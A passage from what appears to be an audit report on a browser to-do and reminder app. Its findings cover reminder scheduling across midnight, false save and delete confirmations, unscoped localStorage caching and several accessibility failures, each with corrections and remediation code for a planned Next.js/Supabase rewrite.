**Correction.** The original description under-stated the reach: **the same false confirmation exists in db mode.** L213 queues the write on a promise chain and L256 flashes "Saved." synchronously, so the toast always precedes the write; a later failure produces a second, contradictory toast from `failMsg()`. The realistic trigger is also not only quota — in the Artifacts iframe, partitioned or blocked storage makes `localStorage.setItem` (or the property access itself) throw, and both `LS()` and `LSset()` swallow that identically.

**Remediation.** The rule has to be stated once for both paths: **the toast is emitted by the write's completion, never by the call site.** Fixing only `LSset` leaves the db branch with the same defect.

```js
const LSset=(k,v)=>{try{localStorage.setItem(k,JSON.stringify(v));return true}catch(e){return {ok:false,code:e&&e.name==='QuotaExceededError'?'quota_exceeded':'storage_unavailable'}}};
function persist(t){
  if(preview)return Promise.resolve();
  if(mode==='db')return chain(t.id,()=>col.doc(t.id).set(body(t)));
  const r=LSset('dt.tasks',tasks);
  return r===true?Promise.resolve():Promise.reject(r);
}
// save(): persist(t).then(()=>flash('Saved.')).catch(e=>flash(failMsg(e)));
```

**Rewrite note.** The defect is "confirm success before the write resolves", and it ports directly into Supabase. Never render a success toast from the mutation call site: drive it from `onSuccess`, and render `onError` with the real PostgREST error. If an offline cache is kept, a queued write is "pending", not "Saved". Show an explicit per-task sync state (pending / saved / failed) instead of a one-shot toast.

**Merged from** (4 raw reports): storage, dos, correctness ×2.

---

#### DT-08 — Reminder firing is a minute-of-day window: cross-midnight leads never fire, and anything missed while the tab was closed is dropped silently

| | |
|---|---|
| **Severity** | High |
| **Category** | correctness |
| **CWE** | CWE-682: Incorrect Calculation |
| **Location** | `src/index.html:320` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
if(nm>=at&&nm-at<=15&&!fired.has(k)){fired.add(k);LSset('dt.fired.'+today,[...fired]);notify(t)}
```

**Description.** `at` is a minute-of-day, `mins(t.time)-t.remind` (L319), with no clamp and no wrap to the previous day; `nm` is always in [0,1439]. Two consequences follow from the one predicate.

1. **Cross-midnight leads.** When the lead crosses midnight `at` goes negative. `nm>=at` is then trivially true, so the gate reduces to `nm<=at+15` — and non-delivery requires `at < -15`. A 00:30 task with a 60-minute lead has `at=-30`, needs `nm<=-15`, and **never fires at all**. `tick()` only ever iterates `dayTasks(today)` (L317), so there is no evening tick on the previous day that could catch it.
2. **No catch-up ledger.** The `nm-at<=15` term gives each reminder a 16-wall-clock-minute delivery window and nothing else. The key is written into `fired` only at the moment it actually fires, so a reminder missed because the laptop was shut or the tab was closed leaves **no record, is never retried, and is never surfaced as missed**.

Both are closed by the same fix.

**Attack path.** None required.

**Impact.** Silent, permanent non-delivery of reminders the app has explicitly confirmed as set, for the single feature the app exists to provide. The failure mode is worst in the most ordinary condition — a closed laptop over lunch — and the user gets no "you missed 3 reminders" state on return.

**Correction.** The original cross-midnight example was simply wrong and is withdrawn. A 01:00 task with a 60-minute lead gives `at = mins('01:00') - 60 = 0`, which is 00:00 — the correct fire minute. It fires on time, not an hour late. The accurate statement: **a reminder never fires only when `mins(t.time) - t.remind < -15`**, i.e. the 60-minute lead on tasks timed 00:00–00:44, and the 30-minute lead on tasks timed 00:00–00:14. Leads that cross midnight by 15 minutes or less still fire, just at 00:00 rather than at the intended previous-day minute (e.g. 00:00 + 15min lead → `at=-15`, fires only at `nm===0`, which the 15-second interval makes near-certain). The dropped-while-closed half needs no correction and is the broader of the two.

**Remediation.** Stop reasoning in minutes-of-day.

```js
// per occurrence, an absolute instant
const dueAt = t => fromYmd(t.date).getTime() + mins(t.time)*60000 - t.remind*60000;

// delivery ledger keyed on occurrence identity, not on mutable fields
const occKey = (t, occurrenceDate) => `${t.id}|${occurrenceDate}`;

// on each tick: deliver everything due and undelivered, coalescing the stale
const overdue = occurrences().filter(o => o.dueAt <= Date.now() && !ledger.has(o.key));
const fresh   = overdue.filter(o => Date.now() - o.dueAt <= 15*60000);
fresh.forEach(notify);
if (overdue.length > fresh.length) summarise(overdue.length - fresh.length); // "N missed"
overdue.forEach(o => ledger.add(o.key));
```

Note that `dayTasks(today)` at L317 is itself part of the bug: nothing on the previous day is ever considered, so a previous-day evening tick cannot exist.

**Rewrite note.** This is the core scheduling logic and it will be ported. Store `due_at timestamptz` per occurrence (generated from the repeat rule) plus a `delivered_at` column, and let the server decide what is due — a pg_cron or Edge Function job driving Web Push, with the client only rendering. Keep the user's IANA timezone on the profile row and do all arithmetic in that zone, never in the browser's current offset; otherwise DST transitions reintroduce exactly this class. Unit-test five cases: lead crossing midnight by more than 15 minutes, **lead crossing midnight by 0–15 minutes** (which today misfires at 00:00 rather than not firing, and so would pass a test that only checks "did it fire"), DST spring-forward, DST fall-back, and a 48-hour gap with no client online.

**Merged from** (3 raw reports): correctness ×2, dos.

---

### MEDIUM

---

#### DT-02 — Title and Details form controls have no programmatic label

| | |
|---|---|
| **Severity** | Medium |
| **Category** | a11y |
| **WCAG** | 1.3.1 Info and Relationships (A); 3.3.2 Labels or Instructions (A); 4.1.2 Name, Role, Value (A) |
| **Location** | `src/index.html:301` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
  <fieldset class="sect"><legend>Title</legend><input id="f-title" name="t_title" maxlength="120" placeholder="What needs doing?" value="${esc(e.title)}" autocomplete="off"></fieldset>
```

**Description.** `<legend>` names the `<fieldset>` group, not the control inside it. Neither `#f-title` (L301) nor the `t_details` textarea (L302) has a `<label for>`, a wrapping `<label>`, an `aria-label` or an `aria-labelledby` — `grep -n 'label for' src/index.html` returns nothing. Both controls fall back to their `placeholder` for naming. The surrounding controls do it correctly: Time and Date at L303 are implicitly labelled (`<label>Time<input type="time" …></label>`), and the Category radios at L305 are a genuine group where `<fieldset>/<legend>` is the right construct. So the two fields that hold every piece of user content in the app are the only two using placeholder-as-label. The textarea at L302 has no `id` at all, so a label cannot be bound to it without adding one.

**Impact.** No persistent visible label on the two free-text fields: nothing to click to focus, nothing left on screen once the user starts typing, and the hint is the first thing lost under heavy zoom or machine translation. The fields are still announced, so the practical cost is orientation rather than total inaccessibility.

**Correction.** The finding overstates the failure. `placeholder` is the documented last-resort step in the HTML-AAM accessible-name computation, so both controls do have an accessible name ("What needs doing?", "Notes, steps, links or people involved"), computed from an attribute that stays in the DOM after the user types — screen-reader announcement and voice-control targeting work, and 4.1.2 is arguably met. Drop the claims that the placeholder "is not an accessible name", that it "disappears on input" for naming purposes, and that the missing label "blocks any `aria-describedby` error wiring" — `aria-describedby` works on an unlabelled input and the two are independent. What remains, and is a real failure, is placeholder-only labelling against 1.3.1 and 3.3.2.

**Remediation.** Replace the single-control `<fieldset>/<legend>` wrappers with real labels, and give the textarea an id. Keep the fieldset only for the Category radios at L305.

```html
<label class="lbl" for="f-title">Title</label>
<input id="f-title" name="t_title" maxlength="120" value="${esc(e.title)}" autocomplete="off">

<label class="lbl" for="f-details">Details</label>
<textarea id="f-details" name="t_details" maxlength="2000">${esc(e.details)}</textarea>
```

**Rewrite note.** JSX gives no labels for free. Build the task form on a labelled primitive — a `<Field label id>` wrapper, or react-hook-form plus a headless field component — so an input cannot be rendered without an id-bound `<label>`. Enable `jsx-a11y/label-has-associated-control` and make `next lint` a required CI check. The rule will not catch a regression to `aria-label`-only or placeholder-only labelling, so the shared `<Field>` component, not the linter, is the actual guarantee.

---

#### DT-04 — Destructive delete confirmation is never announced and destroys the focus of the button that opened it

| | |
|---|---|
| **Severity** | Medium |
| **Category** | a11y |
| **WCAG** | 4.1.3 Status Messages (AA); 2.4.3 Focus Order (A); 3.3.4 Error Prevention (AA) |
| **Location** | `src/index.html:295` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  ${confirmDel?`<div class="confirm"><p>Delete “${esc(t.title)}”${t.repeat!=='once'?' from every day it repeats':''}? This can’t be undone.</p><div class="acts"><button class="btn danger" data-a="delyes">Delete</button><button class="btn" data-a="delno">Keep it</button></div></div>`
```

**Description.** Pressing Delete runs `if(a==='del'){confirmDel=true;renderPanel()}` (L409), and renderPanel() replaces the whole of `#panel.innerHTML` (L288, L291). The Delete button that received the click lives inside that subtree, so it is detached mid-interaction and `document.activeElement` falls to `<body>`. The confirmation injected at L295 is a plain `<div class="confirm">` — no `role="alertdialog"`, no `aria-modal`, no live region, and no focus call. The only `aria-live` region in the document is `#toasts` at L159, which this block does not write into, so nothing is announced. The same wholesale swap happens on the "Keep it" path (L410) and on `close` (L405), neither of which restores focus either. The file already contains the right idiom — L284 stores a pending `refocus` id and re-focuses the matching `.chk` after the list re-render — so the omission is specific to the confirm flow.

**Impact.** An irreversible action is gated behind a confirmation step that a screen-reader user never perceives, and the keyboard user is dumped at the top of the document in the middle of it. Recovering means tabbing back in from `<body>` with no announcement that a decision is pending.

**Correction.** The description holds; one claim in the stated impact does not. "Tab back in and press the first button found — which is the red Delete" is wrong. From `<body>`, Tab goes to the first focusable element in document order: the `Test pop-up` button in `#sys` (L59, always rendered), then prev/today/next, then the task list, then the panel's own close button (L291). The red Delete is nowhere near first, so the accidental-confirmation scenario is not real. The defect is the missing announcement and the lost focus.

**Remediation.** Give the confirm block dialog semantics and drive focus explicitly across the `innerHTML` swap, reusing the pending-focus idiom at L284.

```js
// in renderPanel()
${confirmDel?`<div class="confirm" role="alertdialog" aria-modal="true" aria-labelledby="cd-q">
  <p id="cd-q">Delete “${esc(t.title)}”…? This can’t be undone.</p>
  <div class="acts"><button class="btn danger" data-a="delyes">Delete</button>
  <button class="btn" id="cd-keep" data-a="delno">Keep it</button></div></div>`:…}

// at the end of renderPanel(), after the innerHTML assignment
if(confirmDel){const k=$('#cd-keep');if(k)k.focus()}            // safe option takes focus
else if(returnToDel){const b=$('#panel [data-a="del"]');if(b)b.focus();returnToDel=false}
// and in the #panel handler: if(a==='delno'){confirmDel=false;returnToDel=true;renderPanel()}
```

Rendering the confirmation into a separate node instead of destroying `#panel` is the cleaner alternative.

**Rewrite note.** Port the confirm step as an AlertDialog primitive (Radix `AlertDialog` or React Aria `AlertDialog`), which supplies the role, the announcement, the focus move and the focus return for free; set the initial focus on the cancel action. Back it with a soft delete — a `deleted_at timestamptz` column on `tasks`, with the RLS select policy filtering `deleted_at is null` — plus an undo toast, so the confirmation dialog is not the only thing standing between the user and permanent loss.

---

#### DT-05 — Focus indicator is invisible on every toast button — outline colour equals the toast background

| | |
|---|---|
| **Severity** | Medium |
| **Category** | a11y |
| **WCAG** | 2.4.7 Focus Visible (A); 1.4.11 Non-text Contrast (AA) |
| **Location** | `src/index.html:26` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
:focus-visible{outline:3px solid var(--acc);outline-offset:2px}
```

**Description.** The global focus ring is `var(--acc)`, defined at L17 as `light-dark(#0b0c0c,#b8f5d0)`. The toast surface is `var(--ink)` — `light-dark(#0b0c0c,#eef2f0)` — applied at L148 (`.toast{…background:var(--ink);color:var(--bg)…}`). In light mode both tokens resolve to `#0b0c0c`, so the ring is drawn in exactly the toast's background colour. In dark mode it is mint `#b8f5d0` on near-white `#eef2f0`, roughly 1.2:1. `outline-offset:2px` pushes the ring outside the button's border box but still well inside the toast's 16px padding, so it lands on the toast surface and the mint background of the first button does not rescue it. The affected controls are the three built at L332 — Done, Snooze 10 min and Dismiss — which are the entire interaction surface of the reminder system. The toast's own text keeps normal contrast; only the focus indicator fails.

**Impact.** A keyboard user tabbing into a reminder toast cannot tell which of the three buttons they are on, so "Done" and "Dismiss" are indistinguishable until pressed. The same reminder can still be completed from the main list or the detail panel, where the ring contrasts normally, so the failure is confined to the toast.

**Remediation.** Scope a ring colour for inverted surfaces, or make the ring two-tone so one half always contrasts.

```css
.toast :focus-visible{outline-color:var(--bg)}
/* or, surface-independent: */
:focus-visible{outline:3px solid var(--acc);outline-offset:2px;box-shadow:0 0 0 6px var(--acci)}
```

**Rewrite note.** These tokens are what get lifted into the new Tailwind/CSS-variable theme, so the bug ports with them. Define `--ring` per surface — a default plus an inverted variant that inverted components (toast, any dark banner) opt into — instead of one global `--acc` ring. Add a unit test over the token table that asserts ring-vs-surface ≥ 3:1 for every (ring, surface) pair in both schemes, so an inverted surface cannot regress silently.

---

#### DT-07 — `del()` skips the `canEdit()` gate, so a delete in `offline`/`loading` mode reports success, never reaches the account, and dumps the account corpus into unscoped localStorage

| | |
|---|---|
| **Severity** | Medium |
| **Category** | correctness |
| **CWE** | CWE-669: Incorrect Resource Transfer Between Spheres |
| **Location** | `src/index.html:257` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
function del(id){const t=tasks.find(x=>x.id===id);if(!t)return;tasks=tasks.filter(x=>x!==t);unpersist(t);sel=null;confirmDel=false;closeSheet();render();flash('Task deleted.')}
```

**Description.** `toggle()` (L238), `openNew()` and `openEdit()` each begin with `if(!canEdit())return flash('Still loading your tasks…')`, where `canEdit()` (L193) is `mode==='db'||mode==='local'`. `del()` at L257 has no such check. It is reachable in both `loading` and `offline`: boot() paints the `dt.cache` corpus before the snapshot arrives (L220-221), the list click handler sets `sel` with no gate (L398-400), renderPanel() emits the Delete button unconditionally (L296), and the panel handler runs `del(sel)` on `delyes` (L411). `unpersist()` (L215) is `if(preview)return;if(mode==='db')chain(t.id,()=>col.doc(t.id).delete());else LSset('dt.tasks',tasks)` — `preview` is false outside the sample flow, so in `loading`/`offline` the else arm fires. The result: the row vanishes from the UI, the account store is never touched, the entire remaining db-sourced corpus is written into `dt.tasks` (which `goLocal()` at L234 later loads as authoritative), and `flash('Task deleted.')` runs unconditionally.

**Attack path.** No attacker required — a transient backend outage, or simply deleting during the loading window before the first snapshot lands, is enough.

**Impact.** A false success confirmation on an irreversible action: the user believes private task text was removed from their account, and it reappears on the next successful load. Separately, account-scoped content is silently promoted into the browser-wide `dt.tasks` key, compounding DT-18.

**Correction.** The `del()` half is fully correct; the `keepSample()`/`startEmpty()` half as originally stated is too broad. Both are reachable only when `preview` is true, and `preview` is set only inside `loaded()` (L235), which runs after mode has already become `db` or `local` — so neither is reachable in `loading` at all. In `offline` (preview set, then the connection drops) `keepSample()` (L240-241) does write the sample corpus to `dt.tasks` through `persist()`'s else arm. `startEmpty()` (L243) is explicitly guarded — `if(mode==='local')LSset('dt.tasks',tasks)` — and writes nothing in offline mode, so it does not belong in this finding at all.

**Remediation.** Fix the write layer first, then the gate. Making `persist()`/`unpersist()` refuse to write outside an editable mode closes the cross-sphere write for every current and future caller; gating at the two dispatchers (`#panel` L404, `#banner`) covers any mutator added later.

```js
function persist(t){
  if(preview)return;
  if(mode==='db')return chain(t.id,()=>col.doc(t.id).set(body(t)));
  if(mode==='local')return LSset('dt.tasks',tasks);
  flash('Not saved — reopen the app to edit.');        // loading / offline: refuse
}
// same shape for unpersist(), and:
function del(id){if(!canEdit())return flash('Still loading your tasks…'); /* … */}
```

**Rewrite note.** The structural defect — one mutation bypassing the readiness gate all its siblings use — ports straight across. In the Next.js build no component should touch a store directly: route every mutation through a single typed mutation layer (a `useTaskMutation` hook over server actions) that checks session and connectivity once, and let Postgres RLS on `tasks` (`auth.uid() = user_id` for select, insert, update and delete) be the backstop so a client-side gate miss cannot write anything. Delete must be a server round-trip whose resolved result drives the toast, not an optimistic local array filter that flashes success unconditionally.

**Merged from** (4 raw reports): `authz: del() is the only mutation not gated by canEdit()`; `storage: Delete in loading/offline mode writes the db-sourced corpus into dt.tasks and falsely reports success`; `privacy: Deleting a task while in offline or loading mode copies the account-sourced task corpus into the local-mode dt.tasks key`; `correctness: del(), keepSample() and startEmpty() skip the canEdit() gate`.

---

#### DT-09 — `goLocal()` discards the cached real tasks it has already rendered

| | |
|---|---|
| **Severity** | Medium |
| **Category** | correctness |
| **CWE** | CWE-636: Not Failing Securely |
| **Location** | `src/index.html:234` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
function goLocal(msg){mode='local';status=msg;tasks=(LS('dt.tasks')||[]).map(x=>norm(x.id,x));loaded();render()}
```

**Description.** boot() loads `dt.cache` into `tasks` and renders it at L220-221, so the user's real day is on screen before the snapshot arrives. If the account store then turns out to be unreachable — no `col` (L226) or a snapshot error while still loading (L232) — `goLocal()` overwrites `tasks` with `dt.tasks` with no guard at all. `dt.tasks` is never written while `mode==='db'`, because `persist()`/`unpersist()` (L214-215) take the `chain` branch and `startEmpty()` (L243) writes only when `mode==='local'`. For an account user that key is therefore empty, and the already-rendered real tasks are replaced by nothing. `loaded()` (L235) then runs `if(!tasks.length&&!LS('dt.nosample')){preview=true;tasks=sample();sel=null}` and may install eight synthetic tasks, with `tick()` arming real reminders for them.

**Impact.** On a transient backend failure the user's real cached day disappears from the screen while the status line reports a storage-mode change rather than a failure to load. Any edit made from that state is written to `dt.tasks` and diverges permanently from the account copy.

**Correction.** The discard is real and unconditional, but the sample substitution is gated and the finding quotes only half the condition. `loaded()` tests `!tasks.length && !LS('dt.nosample')`. A user who has passed the onboarding banner on this device — `keepSample()` (L240) or `startEmpty()` (L243), both of which set `dt.nosample` — gets an empty day reading "Nothing planned for this day", not the eight fabricated tasks. The fictional day ("Review overnight alerts", "Team stand-up") appears only for an account user who never saw the banner on this device. The authoritative record is also not destroyed: `dt.cache` is rewritten only from a non-cached snapshot (L230) and local edits go to a different key, so the damage is a wrong display plus a divergent local copy.

**Remediation.** Keep whatever is already painted, and gate onboarding on a real empty result rather than on an empty in-memory array.

```js
let serverSaidEmpty=false;      // set only in the snapshot handler, on an actual 0-row read

function goLocal(msg){
  mode='local';status=msg;
  const local=LS('dt.tasks');
  if(Array.isArray(local)&&local.length)tasks=local.map(x=>norm(x.id,x));
  // else: keep the dt.cache corpus already rendered at L220-221
  loaded();render();
}
function loaded(){
  if(serverSaidEmpty&&!tasks.length&&!LS('dt.nosample')){preview=true;tasks=sample();sel=null}
  tick();
}
```

**Rewrite note.** The same shape recurs with any cache-then-fetch client. Use one cache — a React Query persister keyed by `session.user.id` — as both the optimistic paint and the offline fallback; do not keep a second, differently-keyed store that an error path can swap in. Gate the onboarding/sample state on "the Postgres query returned zero rows", never on "the array is empty", since the latter is also true during every failure. `dt.nosample` is doing load-bearing work it was not designed for: make it a column on the user profile row (`profiles.onboarded_at`), not a localStorage boolean.

---

#### DT-10 — Task row is a focusable `<li>` acting as a button, with no button role and an interactive button nested inside it

| | |
|---|---|
| **Severity** | Medium |
| **Category** | a11y |
| **WCAG** | 4.1.2 Name, Role, Value (A); 1.3.1 Info and Relationships (A) |
| **Location** | `src/index.html:280` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
    return `<li class="task${dn?' done':''}${t.id===sel?' sel':''}" data-id="${esc(t.id)}" tabindex="0">
```

**Description.** `item()` at L280 emits an `<li>` carrying `tabindex="0"`, which the delegated click handler at L396-400 treats as the open-details control (`const li=e.target.closest('.task'); … sel=id; render(); openSheet()`), and which L402 gives button keyboard semantics (`if((e.key==='Enter'||e.key===' ')&&e.target.classList.contains('task')){e.preventDefault();e.target.click()}`). It is a button in every behavioural respect, but it sits in a `<ul>` so its role stays `listitem`, which does not support name-from-content and carries no activation affordance. The Done control is a real `<button class="chk" data-act="toggle" aria-pressed>` nested inside that same focusable element, so the row contributes a focus stop whose announced content is static list text followed by a button.

**Impact.** The app's primary navigation affordance — open a task's details — is announced as inert list content, so an assistive-technology user tabbing the list hears task text with no indication that pressing Enter does anything.

**Correction.** One sub-claim does not hold at runtime: the two activation targets do not conflict. The click handler checks `e.target.closest('[data-act=toggle]')` first and returns (L399), so clicking Done never also opens the panel. The real defect is the role/semantics mismatch, not overlapping hit targets.

**Remediation.** Make the row's primary action a real control and drop the handler on the container. `role="button"` on the `<li>` is not an acceptable substitute, because that would nest a button inside a button-role element.

```js
return `<li class="task${dn?' done':''}${t.id===sel?' sel':''}" data-id="${esc(t.id)}">
  <button class="rowbtn" data-act="open">
    <span class="tm">…</span><span class="tx">${esc(t.title)}</span><span class="mt">…</span>
  </button>
  <button class="chk" data-act="toggle" aria-pressed="${dn}" aria-label="Done: ${esc(t.title)}">…</button>
</li>`;
```

With a real button the keydown handler at L402 can be deleted entirely — it exists only to synthesise Enter/Space on the `<li>`.

**Rewrite note.** The row-as-clickable-div pattern is the default thing a React developer writes and reproduces this exactly. Build `<TaskRow>` as an `<li>` containing a real `<button>` for "open details" and a real `<input type="checkbox">` (or a `role="checkbox"` button) for done, with no `onClick` on the container and no `tabIndex` on the `<li>`. Enable `jsx-a11y/no-noninteractive-element-interactions` and `jsx-a11y/no-noninteractive-tabindex` in `next lint` to catch the regression.

---

#### DT-11 — Day navigation, progress, status and "next up" all change silently — no status announcement anywhere in the header

| | |
|---|---|
| **Severity** | Medium |
| **Category** | a11y |
| **WCAG** | 4.1.3 Status Messages (AA); 3.2.2 On Input (A) |
| **Location** | `src/index.html:266` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  $('#rel').textContent=diff===0?'Today':diff===1?'Tomorrow':diff===-1?'Yesterday':diff>0?`In ${diff} days`:`${-diff} days ago`;
```

**Description.** render() rewrites seven pieces of header state and not one of them is in a live region: `#rel` (L266), `#dname` and `#ddate` (L267-268), `#count` (L270), the progressbar's `aria-valuenow` (L271), `#countl` (L272), `#nextup` (L275) and `#status` (L276). The markup backing them is plain — `<p id="rel">` (L63), plain spans at L64, `<b id="count">`/`<span id="countl">` (L72), `<p id="nextup">` (L74), `<span id="status">` (L137) — and `role="progressbar"` at L73 is not a live region. The only `aria-live` in the whole file is the toast container at L159, which none of these write into. Prev/Next/Today (L390-392) mutate `view` and call render() with no announcement of any kind. `#status` is where the durability warning lives ("Saved in this browser only", "Sample day, not saved"), so that warning is sighted-only.

**Impact.** Day navigation produces no confirmation that anything happened. More seriously, a user can work an entire session without ever learning that their changes are going to browser storage rather than to their account.

**Correction.** The 3.2.2 On Input citation is wrong and should be dropped: 3.2.2 covers a change of context caused by changing a setting, not content updates following a button press. 4.1.3 Status Messages (AA) is the applicable criterion here, and 2.4.3 Focus Order applies to the Today-button focus drop at L269 (DT-12).

**Remediation.** Give `#status` `role="status"` — it changes only on a mode change, so it is safe to annotate directly — and announce the day from a dedicated one-shot region written by the nav handlers. Do not mark `#count`/`#countl`/`#nextup` as live regions: render() re-runs every wall-clock minute (L324), which would turn the header into a once-a-minute announcer.

```html
<span id="status" class="status" role="status">Loading your tasks…</span>
<p id="live" class="visually-hidden" role="status" aria-live="polite"></p>
```

```js
const announceDay=()=>{$('#live').textContent =
  `${$('#dname').textContent} ${$('#ddate').textContent}, ${$('#count').textContent} done`};
$('#prev').onclick=()=>{view=addDays(view,-1);sel=null;editing=null;render();announceDay()};
// same for #next and #today
```

**Rewrite note.** Porting the header to JSX adds no announcements. Add one app-level polite live region in the root layout plus an `announce(message)` helper exposed through context, called by the day navigation and by every persistence-mode transition. Drive the persistence state from the React Query / Supabase Realtime connection status so "offline — changes not saved" is announced, not merely rendered. Keep the per-minute re-render out of the live region: derive the clock-dependent values in a separate component that never writes to it.

---

#### DT-12 — The Today button is disabled while it still holds focus, dropping focus to `<body>`

| | |
|---|---|
| **Severity** | Medium |
| **Category** | a11y |
| **WCAG** | 2.4.3 Focus Order (A); 3.2.2 On Input (A) |
| **Location** | `src/index.html:269` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  $('#today').disabled=diff===0;
```

**Description.** The handler at L392 is `$('#today').onclick=()=>{view=ymd(new Date());sel=null;editing=null;render()}`. render() recomputes `diff` at L265 from the newly-set `view`, so L269 synchronously sets `disabled=true` on the element that is handling the click. A disabled `<button>` is not focusable, so the UA removes focus and `document.activeElement` becomes `<body>`. The button is only clickable when `diff!==0`, so there is no path in which a successful activation leaves it enabled — every press loses focus. The tab order also changes shape as the user moves between days, since the control enters and leaves the sequence.

**Impact.** The keyboard user is returned to the top of the document after every "Today" press, and must tab forward through the system banner and the day controls to get back to where they were.

**Correction.** The mechanism is accurate; the WCAG mapping is over-broad. 3.2.2 On Input concerns a change of context caused by changing a setting, not by activating a button, where the change is user-requested. Cite 2.4.3 Focus Order alone.

**Remediation.** Keep the control focusable and convey the inert state with `aria-disabled`.

```js
// render()
const b=$('#today');
b.setAttribute('aria-disabled',String(diff===0));
b.classList.toggle('inert',diff===0);        // styles it like a disabled control
// handler
$('#today').onclick=e=>{
  if(e.currentTarget.getAttribute('aria-disabled')==='true')return;
  view=ymd(new Date());sel=null;editing=null;render();
};
```

If you prefer moving focus to the day heading instead, `#dname`/`#ddate` (L267-268) must first be given `tabindex="-1"`, or the focus call is a silent no-op.

**Rewrite note.** `disabled={isToday}` is the obvious React translation and reproduces the bug exactly. Establish the rule in the shared `<Button>` component: an `inactive` prop renders `aria-disabled` plus a guarded handler, and the real `disabled` attribute is reserved for controls that can never be the active element when they go inert. Cover it with a Playwright assertion that `document.activeElement` is still the Today button after it is pressed.

---

#### DT-14 — Form controls and unselected category chips have ~1.1–1.25:1 boundary contrast — no perceivable field outline in either scheme

| | |
|---|---|
| **Severity** | Medium |
| **Category** | a11y |
| **WCAG** | 1.4.11 Non-text Contrast (AA) |
| **Location** | `src/index.html:121` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
form input:not([type=radio]),form select,form textarea{display:block;width:100%;min-height:44px;font-size:16px;font-weight:400;padding:10px 12px;border:1.5px solid var(--line);border-radius:12px;background:var(--bg);color:var(--ink);margin-top:6px}
```

**Description.** Every text input, select and textarea in the form gets `border:1.5px solid var(--line)` over `background:var(--bg)`, and the form lives in `#panel`, whose surface is `var(--card)` (L105). The L17 palette makes those three tokens near-identical: light mode is border `#e3e7e5` on card `#f4f7f5` = 1.16:1, with a white fill on the same card at 1.08:1; dark mode is border `#262b28` on card `#141816` = 1.25:1. The border is the only thing distinguishing a field from the surface behind it, and 1.4.11 requires 3:1 for the visual boundary of a user-interface component. The same `--line` border is used for the unselected category chips at L128, where it matters more: the real radio is `opacity:0` (L127), so the chip's border colour is the sole indicator of checked versus unchecked state.

**Impact.** On the app's only data-entry surface, a low-vision user cannot locate the fields or tell which category chip is selected. The chip case is also a colour-only state indicator, independent of the contrast ratio.

**Correction.** Two of the three ratios in the original finding were slightly off, without changing the conclusion: dark mode is 1.25:1, not 1.36:1, and white fill on the light card is 1.08:1, not 1.03:1. The scope should also be narrowed — `.btn` (L24) uses the same border but carries a visible text label, which arguably satisfies component identification, so the strong 1.4.11 failures are the form controls at L121 and the unselected `.seg` chips at L128.

**Remediation.** Introduce a dedicated token rather than darkening `--line` globally — `--line` is also used for list separators and `.chip` (L97), where a 3:1 rule would be visually wrong. Evaluate every assertion twice, once per `light-dark()` branch.

```css
:root{ --field-line: light-dark(#767e79, #7d8782); }   /* >=3:1 against --card in both schemes */
form input:not([type=radio]), form select, form textarea,
.seg span { border: 1.5px solid var(--field-line); }
.seg input:checked + span { border-color: var(--fink); box-shadow: inset 0 0 0 1.5px var(--fink); }
```

Give the selected chip a non-colour cue as well (the inset double border above, or a check glyph), so the state is not carried by hue alone.

**Rewrite note.** The `:root` palette at L17 is exactly what gets lifted into the new Tailwind theme, so the ratios come with it. Fix the tokens at the point of porting: define `--field-line` and `--ring` separately from the decorative `--line`, and add a unit test over the token table that asserts, for each scheme, border-vs-surface ≥ 3:1 and text-vs-surface ≥ 4.5:1 for every pair actually used together. A test over the hex values is cheap and catches every later palette tweak, which visual review will not.

---

#### DT-16 — Empty-title validation error is signalled only by swapping the placeholder

| | |
|---|---|
| **Severity** | Medium |
| **Category** | a11y |
| **WCAG** | 3.3.1 Error Identification (A); 3.3.3 Error Suggestion (AA); 4.1.3 Status Messages (AA) |
| **Location** | `src/index.html:251` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  if(!title){f.t_title.focus();f.t_title.placeholder='Give the task a title';return}
```

**Description.** The form is opened `novalidate` at L300 and the input at L301 has no `required`, so the browser's own error surfacing is switched off. The only error signal in the entire save path is a mutated `placeholder`. There is no `aria-invalid`, no error element, no `aria-describedby`, and nothing written to a live region — the single `aria-live` in the file is the toast container at L159, and save() returns at L251 before any `flash()` call. The ordering on that line makes it worse than it looks: `focus()` runs *before* the placeholder is swapped, so assistive technology computes the field's name from the old placeholder and never sees the new text. On a second submission the field is already focused, so `focus()` is a no-op and literally nothing changes in the accessibility tree.

**Impact.** A rejected submission is indistinguishable from a dead button. The user presses "Add task" repeatedly with no indication of what is wrong or which field is at fault.

**Correction.** One premise needs adjusting. "A field that has no accessible name to begin with" is too strong — per the accessible-name computation the `placeholder` serves as a fallback name, so the field is announced as "What needs doing?". That makes the ordering defect, not namelessness, the mechanism: the error text is never announced, even as a name. The conclusion the finding draws is unchanged.

**Remediation.** Render a real error element, wire it with `aria-describedby` and `aria-invalid`, and set the message before moving focus. Clear it on the next input, or the field's name stays "Give the task a title" permanently after one failure.

```html
<label for="f-title">Title</label>
<input id="f-title" name="t_title" maxlength="120" aria-describedby="f-title-err">
<p id="f-title-err" class="err" role="alert"></p>
```

```js
const err=$('#f-title-err');
if(!title){
  err.textContent='Enter a title for the task.';
  f.t_title.setAttribute('aria-invalid','true');
  f.t_title.focus();                       // after the message exists, not before
  return;
}
f.t_title.oninput=()=>{err.textContent='';f.t_title.removeAttribute('aria-invalid')};
```

**Rewrite note.** Rebuild validation schema-driven: one zod schema for the task shape, `react-hook-form` with `zodResolver`, and a shared `<FieldError>` component that emits the `id` / `aria-describedby` / `aria-invalid` triple automatically, so no field can show an error without announcing it. Reuse the identical zod schema in the server action or route handler that writes to Supabase, so the client is not the only validator, and mirror the hard limits (`title` 120 chars, `details` 2000) as Postgres `check` constraints on the `tasks` table.

---

#### DT-18 — Account-scoped task data is cached to an unscoped, never-cleared localStorage key

| | |
|---|---|
| **Severity** | Medium |
| **Category** | authz |
| **CWE** | CWE-524: Use of Cache Containing Sensitive Information |
| **Location** | `src/index.html:230` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
